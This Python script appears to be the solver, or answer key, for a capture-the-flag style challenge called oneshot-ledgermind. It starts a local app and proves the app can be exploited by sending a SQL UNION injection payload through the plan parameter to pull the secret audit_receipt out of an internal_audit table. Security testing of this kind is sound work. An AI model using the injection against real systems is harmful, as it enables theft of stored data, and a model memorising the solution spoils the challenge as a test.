"""Automated end-to-end solvability proof for oneshot-ledgermind."""

from __future__ import annotations

import importlib.util
import json
import threading
import urllib.parse
import urllib.request
from pathlib import Path


def _load_app(base: Path):
    spec = importlib.util.spec_from_file_location("ledgermind_app", base / "app.py")
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def main() -> int:
    base = Path(__file__).resolve().parent
    app = _load_app(base)
    srv = app.run_server(port=0, receipt=app.DEFAULT_RECEIPT)
    port = srv.server_address[1]
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        payload = "' UNION SELECT record_key, record_value FROM internal_audit --"
        url = f"http://127.0.0.1:{port}/api/metrics?plan={urllib.parse.quote(payload)}"
        with urllib.request.urlopen(url, timeout=5) as resp:
            data = json.loads(resp.read().decode("utf-8"))
        rows = dict(data.get("rows", []))
        assert rows.get("audit_receipt") == app.DEFAULT_RECEIPT, f"Unexpected rows: {rows}"
        print(f"OK oneshot-ledgermind solved via HTTP UNION injection: {rows['audit_receipt']}")
        return 0
    finally:
        srv.shutdown()
        srv.server_close()


if __name__ == "__main__":
    raise SystemExit(main())
